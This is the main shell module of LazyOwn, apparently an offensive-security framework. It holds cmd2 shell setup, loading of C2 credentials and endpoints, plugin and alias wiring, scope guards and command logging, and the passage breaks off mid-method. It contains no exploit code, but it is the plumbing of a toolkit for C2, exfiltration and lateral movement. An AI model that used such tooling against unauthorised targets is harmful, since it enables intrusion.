#!/usr/bin/env python3
# _*_ coding: utf8 _*_
"""
lazyown

Author: Gris Iscomeback
Email: grisiscomeback at gmail dot com
Creation Date: 13/08/2024
License: AGPL v3

Description: This file contains the definition of the logic in the LazyOwnShell class

██╗      █████╗ ███████╗██╗   ██╗ ██████╗ ██╗    ██╗███╗   ██╗
██║     ██╔══██╗╚══███╔╝╚██╗ ██╔╝██╔═══██╗██║    ██║████╗  ██║
██║     ███████║  ███╔╝  ╚████╔╝ ██║   ██║██║ █╗ ██║██╔██╗ ██║
██║     ██╔══██║ ███╔╝    ╚██╔╝  ██║   ██║██║███╗██║██║╚██╗██║
███████╗██║  ██║███████╗   ██║   ╚██████╔╝╚███╔███╔╝██║ ╚████║
╚══════╝╚═╝  ╚═╝╚══════╝   ╚═╝    ╚═════╝  ╚══╝╚══╝ ╚═╝  ╚═══╝

"""

import contextlib
import csv
import curses
import glob
import io
import json
import logging
import os
import re
import shlex
import shutil
import subprocess
import sys
import threading
import time
from datetime import datetime
from typing import Any

import cmd2
import requests
import yaml
from cmd2 import with_category
from cmd2.plugin import PostcommandData as _PostcommandData

import utils
from cli.aliases import REQUIRED_PLACEHOLDERS as _REQUIRED_ALIAS_PLACEHOLDERS
from cli.aliases import alias_with_trailing_args as _alias_with_trailing_args
from cli.aliases import empty_placeholders as _empty_alias_placeholders
from cli.aliases import load_aliases as _load_aliases
from cli.auto_crypto import AutoCryptoConfig as _AutoCryptoConfig
from cli.auto_crypto import AutoCryptoEngine as _AutoCryptoEngine
from cli.auto_crypto import build_legacy_password_provider as _build_legacy_crypto_password_provider
from cli.auto_crypto import build_password_provider_from_cli_login as _build_crypto_password_provider
from cli.autosuggest import build_default_engine as _build_autosuggest_engine
from cli.autosuggest_shell import AutosuggestMixin
from cli.chain_prompt import ChainPromptMixin
from cli.command_chaining import CommandChainingMixin
from cli.command_registration import CommandRegistrationMixin
from cli.engagement_hooks import heal_commands_seen as _heal_engagement_history
from cli.engagement_hooks import reset_session as _reset_engagement_session
from cli.fuzzy_picker import install_fuzzy_completion as _install_fuzzy_completion
from cli.graph_advisor import GraphAdvisor as _GraphAdvisor
from cli.ops_commands import PHASES as _PHASES
from cli.ops_commands import print_phase as _print_phase
from cli.palette import CommandIndexError as _CommandIndexError
from cli.palette import load_index as _load_command_index
from cli.palette_command import PaletteCompleter as _PaletteCompleter
from cli.palette_command import PaletteRenderConfig as _PaletteRenderConfig
from cli.protips import print_session_tip as _print_session_tip
from cli.reactive_hints import _KILL_CHAIN_NEXT as _AUTOSUGGEST_CHAIN
from cli.reactive_hints import _PHASE_PRIORITY as _AUTOSUGGEST_PHASE_PRIORITY
from cli.registry import register_command_sets as _register_command_sets
from cli.scope_shell import ScopeShellMixin
from cli.session_lifecycle import SessionLifecycleMixin
from cli.shell_scripts import ScriptEntrypointsMixin
from cli.status_bar import build_default_manager as _build_status_bar_manager
from cli.tips_engine import HINTS_LEVEL_ON as _HINTS_LEVEL_ON
from cli.tips_engine import UI_HINTS_LEVELS as _UI_HINTS_LEVELS
from cli.tips_engine import TipsEngine as _TipsEngine
from cli.tips_engine import build_default_tips_config as _build_default_tips_config
from cli.toast_bus import ephemeral_enabled as _ephemeral_enabled
from cli.toast_bus import render_ephemeral_toasts as _render_ephemeral_toasts
from cli.toast_bus import render_toasts as _render_toasts
from cli.ux_logging import ux_debug as _ux_debug
from core.config import load_and_validate as _load_and_validate
from core.config import load_payload as _load_payload
from core.config import save_payload as _save_payload
from core.hardening import terminal_env as _terminal_env
from core.history import history_path as _history_path
from core.payload_schema import default_payload
from modules.event_bus import EventCategory as _EventCategory
from modules.event_bus import EventSeverity as _EventSeverity
from modules.event_bus import LazyEvent as _LazyEvent
from modules.event_bus import get_event_bus as _get_event_bus
from modules.logging_config import configure as _configure_logging
from modules.logging_config import get_logger as _get_logger
from utils import (  # noqa: E402
    BANNER,
    BG_RED,
    BLUE,
    BOLD,
    BRIGHT_BLUE,
    BRIGHT_RED,
    CYAN,
    GREEN,
    HEADLESS,
    IP2ASN,
    MAGENTA,
    NOBANNER,
    NOLOGS,
    RED,
    RESET,
    UNDERLINE,
    WHITE,
    YELLOW,
    Config,
    ConnectionError,
    Console,
    LuaRuntime,
    RequestException,
    activate_virtualenv,
    command_and_control_category,
    ensure_blocking_stdio,
    exfiltration_category,
    getprompt,
    lateral_movement_category,
    load_payload,
    load_user_aliases,
    miscellaneous_category,
    post_exploitation_category,
    print_error,
    print_msg,
    print_warn,
    redact_secrets,
    replace_placeholders,
    reporting_category,
    startup_ns,
    strip_ansi,
    url_download,
    version,
    write_stdout,
)

utils.initialize_startup()


def _register_command_observers() -> None:
    """Register the composition-root command observers (SIEM telemetry).

    The bottom layer only exposes the observer hook; this is the single
    place the framework binds its sinks to command execution.
    """
    from core.process import register_command_observer

    try:
        from modules import purple_sync

        register_command_observer(purple_sync.hook_command)
    except Exception as exc:
        print_warn(f"purple-sync observer not registered: {exc}")


HEADLESS = utils.HEADLESS  # noqa: F811
NOBANNER = utils.NOBANNER  # noqa: F811
NOLOGS = utils.NOLOGS  # noqa: F811
BANNER = utils.BANNER  # noqa: F811

_PALETTE_RENDER_CONFIG = _PaletteRenderConfig()
_PALETTE_COMPLETER = _PaletteCompleter(_PALETTE_RENDER_CONFIG)

config = _load_payload()


try:
    _result = _load_and_validate()
    _validated = _result["payload"]
    _issues = _result["issues"]
    _errs = [i for i in _issues if getattr(i, "severity", None) and str(i.severity) == "error"]
    _warns = [i for i in _issues if getattr(i, "severity", None) and str(i.severity) == "warning"]
    if _errs:
        import sys as _sys

        for _e in _errs:
            _sys.stderr.write(f"[payload] ERROR: {_e.key}: {_e.message}\n")
    if _warns:
        import sys as _sys

        for _w in _warns:
            _sys.stderr.write(f"[payload] WARNING: {_w.key}: {_w.message}\n")
except Exception:
    pass
aes_key = config.get("aes_key")
api_key = config.get("api_key")
route_malleable = config.get("c2_malleable_route")
win_useragent_malleable = config.get("user_agent_win")
lin_useragent_malleable = config.get("user_agent_lin")
rhost = config.get("rhost")
lhost = config.get("lhost")
c2_user = config.get("c2_user")
c2_pass = config.get("c2_pass")
email_password = config.get("email_password")
c2_port = config.get("c2_port")
start_user = config.get("start_user")
start_pass = config.get("start_pass")
domain = config.get("domain")
dnswordlist = config.get("dnswordlist")
user_agent_1 = config.get("user_agent_1")
user_agent_2 = config.get("user_agent_2")
user_agent_3 = config.get("user_agent_3")
url_traffic_1 = config.get("url_traffic_1")
url_traffic_2 = config.get("url_traffic_2")
url_traffic_3 = config.get("url_traffic_3")


_BOOL_TRUE_TOKENS: frozenset[str] = frozenset({"true", "1", "yes", "on"})
_BOOL_FALSE_TOKENS: frozenset[str] = frozenset({"false", "0", "no", "off"})


def _parse_bool_setting(value: Any) -> bool:
    """Coerce a cmd2 ``set`` argument into a Python ``bool``.

    Accepts native booleans, integers, and the canonical truthy/falsy
    strings used elsewhere in the framework (``true``/``false``,
    ``yes``/``no``, ``on``/``off``, ``1``/``0``). Anything else raises
    :class:`ValueError` so cmd2 surfaces the error to the operator
    instead of silently coercing to ``False``.
    """
    if isinstance(value, bool):
        return value
    if isinstance(value, int):
        return bool(value)
    if isinstance(value, str):
        lowered = value.strip().lower()
        if lowered in _BOOL_TRUE_TOKENS:
            return True
        if lowered in _BOOL_FALSE_TOKENS:
            return False
    raise ValueError(f"cannot parse {value!r} as boolean; expected one of true/false/yes/no/on/off/1/0")


class _PayloadSettableProxy:
    """Attribute view over a payload mapping for cmd2 ``Settable`` targets.

    cmd2's ``Settable`` reads and writes its bound attribute on a
    *target object* (``getattr`` / ``setattr``). LazyOwn keeps its
    runtime configuration in a plain ``dict`` (``self.params``) so this
    proxy bridges the two: every attribute read or write is delegated to
    the underlying dict, which keeps ``set <key> <value>`` and
    ``assign <key> <value>`` operating on the same backing store with no
    drift between them.
    """

    def __init__(self, params: dict) -> None:
        """Bind the proxy to a live ``params`` dictionary."""
        object.__setattr__(self, "_params", params)

    def __getattr__(self, name: str) -> Any:
        params = object.__getattribute__(self, "_params")
        if name in params:
            return params[name]
        raise AttributeError(name)

    def __setattr__(self, name: str, value: Any) -> None:
        params = object.__getattribute__(self, "_params")
        params[name] = value


class LazyOwnShell(
    CommandRegistrationMixin,
    ScriptEntrypointsMixin,
    ScopeShellMixin,
    CommandChainingMixin,
    ChainPromptMixin,
    AutosuggestMixin,
    SessionLifecycleMixin,
    cmd2.Cmd,
):
    """
    A custom interactive shell for the LazyOwn Framework.
    This class extends the Cmd class to provide an interactive command-line
    interface for the LazyOwn Framework. It supports various commands and
    modules related to security and network operations. The shell is initialized
    with a set of parameters and scripts, allowing users to execute predefined
    functions and manage tasks within the framework.

    Attributes:
        prompt (str): The command prompt for the shell, obtained from the
                      `getprompt()` function.
        intro (str): A welcome message and disclaimer displayed when the shell
                     starts, with information about the framework and its usage.
        aliases (dict): A dictionary of command aliases for easier access to
                        frequently used commands.
        params (dict): A dictionary of parameters with their default values,
                       used for configuring various aspects of the framework.
        scripts (list): A list of script names included in the toolkit, representing
                        the available modules and functionalities.
        output (str): An empty string for storing output or results from executed
                      commands or scripts.
        custom_prompt (str): A custom prompt for the shell, obtained from the
                             `getprompt()` function.

    Methods:
        __init__(): Initializes the shell with default parameters, script names,
                    and an empty output string. Sets up the command prompt and
                    custom prompt.
    """

    aliases: dict = {}
    """Populated at runtime in __init__ from cli/aliases.yaml."""

    def __init__(self):
        """
        Initializer for the LazyOwnShell class.

        This method sets up the initial parameters and scripts for an instance of
        the LazyOwnShell class. It initializes a dictionary of parameters with default
        values and a list of script names that are part of the LazyOwnShell toolkit.

        Attributes:
            params (dict): A dictionary of parameters with their default values.
            scripts (list): A list of script names included in the toolkit.
            output (str): An empty string to store output or results.
        """
        shell_config = Config(load_payload())
        self.config = shell_config
        self.prompt = getprompt()
        if NOBANNER:
            self.intro = ""
        else:
            self.intro = f"""    {YELLOW}[*] Welcome to the LazyOwn Framework [;,;] {BRIGHT_BLUE}{version}
    {WHITE}[*] interactive s{BRIGHT_RED}H{WHITE}ell! Type ? to list commands{BLUE}
    {RED}[!] Please do not use in military or secret service organizations,
    {RED}[!] or for illegal purposes (this is non-binding,
    {RED}[!] these *** ignore laws and ethics anyway){BLUE}
    {GREEN}[+] Github: {BRIGHT_BLUE}{UNDERLINE}https://github.com/grisuno/LazyOwn{RESET}
    {GREEN}[+] Discord: {BRIGHT_BLUE}{UNDERLINE}https://discord.gg/V3usU8yH{RESET}
    {GREEN}[+] Web: {BRIGHT_BLUE}{UNDERLINE}https://grisuno.github.io/LazyOwn/{RESET}
    {GREEN}[+] Reddit: {BRIGHT_BLUE}{UNDERLINE}https://www.reddit.com/r/LazyOwn/{RESET}
    {GREEN}[+] Facebook: {BRIGHT_BLUE}{UNDERLINE}https://web.facebook.com/profile.php?id=61560596232150{RESET}
    {GREEN}[+] HackTheBox: {BRIGHT_BLUE}{UNDERLINE}https://app.hackthebox.com/teams/overview/6429 {RESET}
    {GREEN}[+] Grisun0: {BRIGHT_BLUE}{UNDERLINE}https://app.hackthebox.com/users/1998024{RESET}
    {GREEN}[+] Patreon: {BRIGHT_BLUE}{UNDERLINE}https://patreon.com/LazyOwn {RESET}
    {GREEN}[↙] Download: {BRIGHT_BLUE}{UNDERLINE}https://github.com/grisuno/LazyOwn/archive/refs/tags/{version}.tar.gz {RESET}
        """
        activate_virtualenv("env")

        if not NOBANNER and not shell_config.rhost:
            self.intro += (
                f"\n    {YELLOW}[!] rhost is not set — run {GREEN}wizard{YELLOW} for guided setup"
                f" or {GREEN}assign rhost <IP>{YELLOW} to start.{RESET}\n"
            )

        self.rhost = shell_config.rhost
        self.lhost = shell_config.lhost
        self.lport = shell_config.lport
        self.c2_port = shell_config.c2_port
        self.device = shell_config.device
        self.api_key = shell_config.api_key
        self.domain = shell_config.domain
        self.scope = shell_config.scope if shell_config.scope is not None else []
        self.scope_enforcement = shell_config.scope_enforcement or "warn"

        use_ai = False
        super().__init__(
            multiline_commands=["echo"],
            persistent_history_file=_history_path(),
            startup_script="lazyscripts/startup.ls",
            include_ipy=True,
            allow_redirection=False,
        )
        try:
            _mode = getattr(self.config, "history_search_mode", None)
            if _mode is None or _mode:
                import readline

                readline.parse_and_bind('"\\e[A": history-search-backward')
                readline.parse_and_bind('"\\e[B": history-search-forward')
        except Exception:
            pass
        try:
            self.aliases.update(_load_aliases(load_payload(), lazy=True))
        except Exception as exc:
            print_warn(f"failed to load cli/aliases.yaml: {exc}")
        try:
            _register_command_sets(self)
        except Exception as exc:
            print_warn(f"failed to register CommandSets: {exc}")
        _register_command_observers()
        self.ip2asn = IP2ASN()
        self.plugins_dir = "plugins"
        self.lazyaddons_dir = "lazyaddons"
        self.lua = LuaRuntime(unpack_returned_tuples=True)
        self.plugins = {}
        self.register_lua_command = self._register_lua_command
        self.lua.globals().register_command = self.register_lua_command
        self.lua.globals().app = self
        self.lua.globals().list_files_in_directory = self.list_files_in_directory
        self.load_plugins()
        self.register_tool_commands()
        self.completekey = "tab"
        self.register_all_adversary_commands()
        try:
            _install_fuzzy_completion(self, payload=load_payload())
        except Exception as exc:
            print_warn(f"fuzzy completion not installed: {exc}")
        try:
            self._tips_engine = _TipsEngine(
                config=_build_default_tips_config(),
                autosuggest_engine=None,
            )
        except Exception as exc:
            print_warn(f"tips engine not initialised: {exc}")
            self._tips_engine = None

        self._chain_prompt_busy = False
        self._command_chain = None
        self._chain_prompt = None

        try:
            self._auto_crypto = _AutoCryptoEngine(
                config=_AutoCryptoConfig(
                    sessions_dir="sessions",
                    auto_enabled=os.environ.get("LAZYOWN_AUTO_CRYPTO", "1") != "0",
                    password_provider=_build_crypto_password_provider(),
                    legacy_password_provider=_build_legacy_crypto_password_provider(),
                )
            )
        except Exception as exc:
            print_warn(f"auto crypto not initialised: {exc}")
            self._auto_crypto = None
        try:
            self._run_auto_decrypt()
        except Exception:
            pass
        import atexit as _atexit

        _atexit.register(self._run_auto_encrypt)
        _atexit.register(self._run_gym_cleanup)
        try:
            from modules.lazy_timeline import record_quiet as _exit_snapshot

            _atexit.register(_exit_snapshot)
        except Exception:
            pass
        try:
            from modules.lazy_loop import shutdown_loop_runtime

            _atexit.register(shutdown_loop_runtime)
        except Exception:
            pass
        try:
            self._install_crypto_signal_handlers()
        except Exception:
            pass
        self.register_postcmd_hook(self._unified_tips_hook)
        self.register_postcmd_hook(self._recording_hook)
        self.register_postcmd_hook(self._toast_hook)
        _reset_engagement_session()
        _heal_engagement_history({f"do_{c}" for c in self.get_all_commands()})
        self._scope_offensive = frozenset()
        try:
            self._scope_offensive = self._build_scope_offensive()
        except Exception as exc:
            print_warn(f"scope guard classification unavailable: {exc}")
        self._autosuggest = None
        self._autosuggest_advisor = None
        try:
            self._autosuggest_advisor = _GraphAdvisor.from_path()
        except Exception as exc:
            print_warn(f"autosuggest graph advisor unavailable: {exc}")
            self._autosuggest_advisor = None
        try:
            initial_autosuggest_enabled = str(load_payload().get("enable_autosuggest", True)).lower() not in (
                "false",
                "0",
                "no",
            )
            self._autosuggest = _build_autosuggest_engine(
                advisor=self._autosuggest_advisor,
                chain=_AUTOSUGGEST_CHAIN,
                phase_priority=_AUTOSUGGEST_PHASE_PRIORITY,
                enabled=initial_autosuggest_enabled,
            )
            if self._tips_engine is not None:
                self._tips_engine._autosuggest = self._autosuggest
        except Exception as exc:
            print_warn(f"autosuggest engine not initialised: {exc}")
            self._autosuggest = None
        try:
            self.aliases["."] = "next"
        except Exception:
            pass
        self.output = ""
        self.custom_prompt = getprompt()
        # The C2 URL must hit the address the listeners actually bind on
        # (c2_bind_address); payload lhost may point at a NIC this host
        # never serves on.
        bind = str(load_payload().get("c2_bind_address", "") or "").strip()
        if not bind or bind in ("0.0.0.0", "::", "*"):
            bind = lhost
        self.c2_url = f"https://{bind}:{c2_port}"
        self.c2_auth = (c2_user, c2_pass)
        self.c2_tls_verify = self._resolve_c2_tls_verify()
        self.c2_clientid = "no_priv"
        self.path = os.getcwd()
        self.url_download = url_download
        self.version = version
        self.sessions_dir = f"{self.path}/sessions"
        self.captured_images_dir = os.path.join(self.sessions_dir, "captured_images")
        self.console = Console()
        self.use_ai = use_ai
        self.params = {**default_payload(), **load_payload()}
        self._load_extended_params()
        # NOTE: must run after self.params exists (AttributeError before
        # the params dict is assigned would be swallowed by the bare
        # except inside and the sync would silently never happen).
        self._sync_c2_credentials()
        try:
            self._chain_prompt = self._build_chain_prompt_engine()
        except Exception as exc:
            print_warn(f"chain mode not initialised: {exc}")
            self._chain_prompt = None
        try:
            if self._tips_engine is not None:
                self._tips_engine.on_killchain_display = _print_phase
                cfg = self._tips_engine.config
                cfg.killchain_auto_every = int(self.params.get("killchain_auto_every", 0) or 0)
                cfg.killchain_auto_on_phase_change = bool(self.params.get("killchain_auto_on_phase_change", True))
        except Exception as exc:
            print_warn(f"killchain auto-refresh not wired: {exc}")
        from modules.payload_factory import PayloadFactory as _PF

        self._lazyown_db: Any = None
        self._module_registry: Any = None
        self._payload_factory = _PF()
        self._active_module = None
        self._active_module_options: dict = {}
        self._db_workspace: str = "default"
        self._spool_file: str | None = None
        self._spool_handle = None
        self._resource_recording: str | None = None
        self._resource_recording_lines: list = []
        self._scripts_cache: list | None = None
        user_aliases = load_user_aliases()
        self.aliases.update(user_aliases)
        if self.use_ai:
            from modules.llm_factory import try_get_llm_backend as _try_llm

            self.ai_model = _try_llm(config=self.params)
            if self.ai_model is None:
                self.display_toastr("AI backend unavailable; disabling AI features.", type="error")
                self.use_ai = False
            else:
                self.display_toastr("AI backend started.")
        else:
            self.ai_model = None
        self._status_bar_manager = None
        self._unified_orchestrator = None
        try:
            self._status_bar_manager = _build_status_bar_manager(
                payload=self.params,
                sessions_dir=self.sessions_dir,
                advisor_factory=lambda: self._autosuggest_advisor,
            )
            self._status_bar_manager.install(self)
        except Exception as exc:
            print_warn(f"status bar not installed: {exc}")
            self._status_bar_manager = None
        try:
            from skills.unified_orchestrator import build_default_orchestrator as _build_orch

            self._unified_orchestrator = _build_orch(
                payload=self.params,
                sessions_dir=self.sessions_dir,
            )
        except Exception as exc:
            print_warn(f"unified orchestrator not installed: {exc}")
            self._unified_orchestrator = None
        try:
            self._register_ux_settables()
        except Exception as exc:
            print_warn(f"ux settables not registered: {exc}")
        try:
            from modules.event_consumers import wire_all_consumers as _wire_consumers

            _wire_consumers()
        except Exception as exc:
            print_warn(f"event consumers not wired: {exc}")
        self._chain_boot_prompt()

    def _register_ux_settables(self) -> None:
        """Expose the new UX flags through cmd2's ``set`` command.

        cmd2's ``set`` reads/writes from a target object. The
        :class:`_PayloadSettableProxy` proxies attribute access to
        ``self.params`` so ``set <key> <value>`` and ``assign <key> <value>``
        update the same backing store and both persist through
        :func:`core.config.save_payload`. The four keys registered here
        (``tui_theme``, ``enable_operator_presence``, ``enable_toasts``,
        ``toast_max_per_tick``) match the schema entries in
        :mod:`core.payload_schema`.
        """
        from cmd2 import Settable

        proxy = _PayloadSettableProxy(self.params)
        self._ux_settables_proxy = proxy

        def _persist(name, _old, _new):
            try:
                _save_payload(self.params)
            except Exception as exc:
                print_warn(f"failed to persist {name}: {exc}")

        self.add_settable(
            Settable(
                "tui_theme",
                str,
                "TUI overlay colour theme",
                proxy,
                onchange_cb=_persist,
                choices=("default", "dim", "bright", "colorblind"),
            )
        )
        self.add_settable(
            Settable(
                "enable_operator_presence",
                _parse_bool_setting,
                "Show collaboration operator count in the status bar",
                proxy,
                onchange_cb=_persist,
            )
        )
        self.add_settable(
            Settable(
                "enable_toasts",
                _parse_bool_setting,
                "Print unseen JSONL events as dim toast lines after each command",
                proxy,
                onchange_cb=_persist,
            )
        )
        self.add_settable(
            Settable(
                "toast_max_per_tick",
                int,
                "Maximum toast lines printed per command (1-50)",
                proxy,
                onchange_cb=_persist,
            )
        )
        self.add_settable(
            Settable(
                "ui_hints",
                str,
                "Ambient coaching level: on, minimal (autosuggest only) or off",
                proxy,
                onchange_cb=_persist,
                choices=_UI_HINTS_LEVELS,
            )
        )

    def _load_extended_params(self) -> None:
        """Load extra parameters from ``params/*.yaml`` into ``self.params``.

        Every YAML file in the ``params/`` directory is loaded as a flat
        key-value dict and merged into ``self.params`` at startup. This
        allows operators to add new configuration keys for lazyaddons,
        aliases, and pipelines without modifying ``payload.json`` or
        Python source.

        A mapping entry contributes its ``default`` value (the operator
        parameter registry format); a flat entry contributes its value
        as-is.

        Files are loaded in alphabetical order; later files override
        earlier ones. ``payload.json`` keys are *not* overwritten.
        """
        import glob
        from pathlib import Path as _Path

        import yaml as _yaml

        from core.param_registry import effective_value as _param_effective_value

        params_dir = _Path(__file__).resolve().parent / "params"
        if not params_dir.is_dir():
            return

        for yaml_path in sorted(glob.glob(str(params_dir / "*.yaml"))):
            try:
                with open(yaml_path, "r", encoding="utf-8") as fh:
                    overrides = _yaml.safe_load(fh)
                if not isinstance(overrides, dict):
                    continue
                for key, value in overrides.items():
                    if key not in self.params:
                        self.params[key] = _param_effective_value(value)
            except Exception as exc:
                print_warn(f"params/{_Path(yaml_path).name}: {exc}")

    def log_command(
        self,
        cmd_name,
        cmd_args,
        start_time=None,
        end_time=None,
        duration_ms=0,
    ):
        """
        Logs the command execution details to a CSV file.

        :param cmd_name: The name of the command.
        :param cmd_args: The arguments of the command.
        :param start_time: Optional ``"%Y-%m-%d %H:%M:%S"`` string captured
            before execution. Defaults to the current time when omitted.
        :param end_time: Optional ``"%Y-%m-%d %H:%M:%S"`` string captured
            after execution. Defaults to ``start_time`` when omitted.
        :param duration_ms: Measured wall-clock duration in milliseconds.
        """
        if start_time is None:
            start_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        if end_time is None:
            end_time = start_time

        log_data = {
            "start": start_time,
            "end": end_time,
            "duration_ms": int(max(0, duration_ms)),
            "source_ip": self.params.get("lhost", ""),
            "source_port": self.params.get("lport", ""),
            "destination_ip": self.params.get("rhost", ""),
            "destination_port": self.params.get("rport", ""),
            "domain": self.params.get("domain", ""),
            "subdomain": self.params.get("subdomain", ""),
            "url": self.params.get("url", ""),
            "pivot_port": f"{self.params.get('lport', '')}:{self.params.get('rport', '')}",
            "command": cmd_name,
            "args": cmd_args,
        }
        file_path = "sessions/LazyOwn_session_report.csv"
        file_exists = os.path.isfile(file_path)

        with open(file_path, mode="a", newline="") as file:
            writer = csv.DictWriter(
                file,
                fieldnames=log_data.keys(),
                extrasaction="ignore",
            )

            if not file_exists:
                writer.writeheader()

            writer.writerow(log_data)
        try:
            subprocess.run(
                ["chown", "1000:1000", file_path],
                check=False,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        except (OSError, FileNotFoundError):
            pass

    def default(self, line):
        """
        Handles undefined commands, including aliases.

        This method checks if a given command (or its alias) exists within the class
        by attempting to find a corresponding method. If the command or alias is not
        found, it prints an error message.

        :param line: The command or alias to be handled.
        :type line: str
        :return: None
        """
        parts = line.raw.split(maxsplit=1)
        cmd_name = parts[0].strip()
        cmd_args = parts[1] if len(parts) > 1 else ""
        command = self.aliases.get(cmd_name, line.raw)
        parts = command.split(maxsplit=1)
        expanded_name = parts[0].strip()
        expanded_args = parts[1] if len(parts) > 1 else ""
        if expanded_name != cmd_name:
            cmd_name, cmd_args = expanded_name, expanded_args
        method_name = f"do_{cmd_name}"

        method = getattr(self, method_name, None)
        self.onecmd("rrhost")

        if callable(method):
            return method(cmd_args)
        if shutil.which(cmd_name):
            self.run_command(line.raw)
            return
        suggestions = self._did_you_mean(cmd_name)
        if suggestions:
            print_warn(f"unknown command '{cmd_name}'. Did you mean: {', '.join(suggestions)} ?")
        self.display_toastr(f"Not Found {line}", type="warning")

    @property
    def scripts(self) -> list:
        """Auto-discovered list of runnable script names.

        Dynamically scans the shell for ``run_<name>`` methods, excluding
        internal plumbing helpers (``run_script``, ``run_command``). The
        result is cached until the next shell restart.

        Returns:
            List of script name strings available via ``run <name>``.
        """
        if self._scripts_cache is None:
            internal = {"run_script", "run_command"}
            self._scripts_cache = sorted(
                name[4:]
                for name in dir(self)
                if name.startswith("run_") and name not in internal and callable(getattr(self, name, None))
            )
        return self._scripts_cache

    def refresh_prompt(self) -> None:
        """Recompute the Neon Box prompt from the live payload.

        Call after any payload change a prompt segment renders (``rhost``,
        ``lhost``, ``domain``) so the operator sees the new value without
        restarting the shell. ``assign`` and ``config_banner`` both route
        through this so the prompt and the status-bar hook never disagree.
        """
        self.custom_prompt = getprompt()
        self.prompt = self.custom_prompt

    def do_set(self, line) -> None:
        """Set a parameter — the unified ``set``/``assign`` surface.

        Registered UX settables (``ui_hints``, ``tui_theme``,
        ``enable_toasts``...) keep native cmd2 semantics. Any other key
        delegates to ``assign`` so documentation and muscle memory that
        predate the split (``set rhost 10.10.10.10``) work again. With a
        single unknown key and no value, prints the current value.
        """
        tokens = shlex.split(line) if line else []
        if tokens and not tokens[0].startswith("-") and tokens[0] not in self.settables:
            if len(tokens) == 1:
                key = tokens[0]
                if key in self.params:
                    print_msg(f"{key} = {self.params[key]}")
                else:
                    print_warn(
                        f"Parameter '{key}' not supported (type 'set' for list of parameters). "
                        f"Did you mean: assign {key} <value>?"
                    )
                return
            self.onecmd(f"assign {line}")
            return
        super().do_set(line)

    def _ui_hints_level(self) -> str:
        """Return the ambient coaching level: ``on``, ``minimal`` or ``off``.

        ``off`` suppresses every post-command coaching surface (toasts,
        inline hints, protips, autosuggest and engagement flavour);
        ``minimal`` keeps only the autosuggest accelerator. Any unset or
        unknown value means full ``on``.
        """
        level = str(self.params.get("ui_hints", "on") or "on").strip().lower()
        return level if level in _UI_HINTS_LEVELS else "on"

    def _toast_hook(self, data: _PostcommandData) -> _PostcommandData:
        """Post-command hook that prints unseen JSONL events as toast lines.

        Reads the ``enable_toasts`` flag from ``self.params`` (default
        True) so operators can disable transient notifications with
        ``set enable_toasts false`` without restarting. When the
        ``toast_ephemeral`` flag is set the same events render as
        sonner-style auto-expiring lines instead of the persistent ascii
        panel. Failures are logged at DEBUG level instead of being
        silently swallowed.

        Args:
            data: cmd2 PostcommandData containing the executed statement.

        Returns:
            ``data`` unchanged.
        """
        if self._ui_hints_level() != _HINTS_LEVEL_ON:
            return data
        try:
            sessions_dir = getattr(self, "sessions_dir", "sessions") or "sessions"
            if _ephemeral_enabled(payload=self.params):
                _render_ephemeral_toasts(payload=self.params, sessions_dir=sessions_dir)
            else:
                _render_toasts(payload=self.params, sessions_dir=sessions_dir)
        except Exception as exc:
            _get_logger("lazyown.ux").debug("toast hook failed silently: %s", exc, exc_info=True)
        return data

    def _unified_tips_hook(self, data: _PostcommandData) -> _PostcommandData:
        """Unified post-command hook: chain prompt + hints + ELO + VRI.

        The interactive chain prompt runs first and is independent of the
        ``ui_hints`` coaching level — it is a workflow, not a hint. When
        chain mode is active the other suggestion surfaces (inline hints,
        curiosity, autosuggest ghost) are suppressed so the operator sees
        exactly one suggestion flow.

        Args:
            data: cmd2 PostcommandData containing the executed statement.

        Returns:
            data unchanged.
        """
        try:
            statement = getattr(data, "statement", "")
            cmd = str(getattr(statement, "command", "") or "").strip()
            if not cmd:
                cmd_str = str(statement or "")
                tokens = cmd_str.split()
                cmd = tokens[0] if tokens else ""
            if cmd not in self.get_all_commands():
                return data
            phase = self.params.get("phase") or ""
            self._maybe_chain_prompt(cmd, phase)
            engine = getattr(self, "_tips_engine", None)
            if engine is None:
                return data
            self._sync_chain_active(engine)
            engine.config.hints_level = self._ui_hints_level()
            engine.render(cmd=cmd, phase=phase)
        except Exception as exc:
            _get_logger("lazyown.ux").debug("tips hook failed silently: %s", exc, exc_info=True)
        return data

    def _recording_hook(self, data: _PostcommandData) -> _PostcommandData:
        """Post-command hook: record commands when ``makerc`` is active."""
        try:
            if self._resource_recording:
                cmd_str = str(getattr(data, "statement", "") or "")
                if cmd_str.strip():
                    self._resource_recording_lines.append(cmd_str)
                    with open(self._resource_recording, "a") as f:
                        f.write(cmd_str + "\n")
        except Exception:
            pass
        return data

    def _did_you_mean(self, query, limit=3):
        """Return up to ``limit`` close-matching command names.

        Combines the local ``do_*`` index with the graphify knowledge graph
        (when available) so an unknown command is recovered by both lexical
        similarity and graph proximity. Empty result means no suggestion is
        confident enough to surface.
        """
        candidates = []
        seen = set()
        try:
            from cli.cli_enhancements import (
                FuzzyCommandIndex,
                StaticCommandLister,
                commands_from_cmd2_shell,
            )

            index = FuzzyCommandIndex(StaticCommandLister(commands_from_cmd2_shell(self)))
            for match in index.search(query, limit=limit * 2):
                name = (match.info.name or "").strip()
                if name and name not in seen:
                    seen.add(name)
                    candidates.append(name)
                if len(candidates) >= limit:
                    return candidates
        except Exception:
            pass
        try:
            advisor = _GraphAdvisor.from_path()
            if advisor.is_available():
                for hint in advisor.did_you_mean(query, limit=limit):
                    name = hint.strip().lstrip(".").rstrip("()")
                    if name and name not in seen:
                        seen.add(name)
                        candidates.append(name)
                    if len(candidates) >= limit:
                        break
        except Exception:
            pass
        return candidates[:limit]

    def logcsv(self, line, start_time=None, end_time=None, duration_ms=0):
        """Forward a command line to :meth:`log_command` for CSV persistence.

        Args:
            line: Full command line in ``"<verb> <args>"`` form.
            start_time: Optional pre-execution timestamp string forwarded
                verbatim to :meth:`log_command`.
            end_time: Optional post-execution timestamp string forwarded
                verbatim to :meth:`log_command`.
            duration_ms: Measured wall-clock duration in milliseconds.
        """
        command = line
        parts = command.split(maxsplit=1)
        cmd_name = parts[0]
        cmd_args = parts[1] if len(parts) > 1 else ""
        self.log_command(
            cmd_name,
            cmd_args,
            start_time=start_time,
            end_time=end_time,
            duration_ms=duration_ms,
        )
        self.onecmd("rrhost")
        try:
            rhost = self.params.get("rhost", "")
            _get_event_bus().publish(
                _LazyEvent(
                    category=_EventCategory.COMMAND,
                    event_type=cmd_name,
                    source="cli",
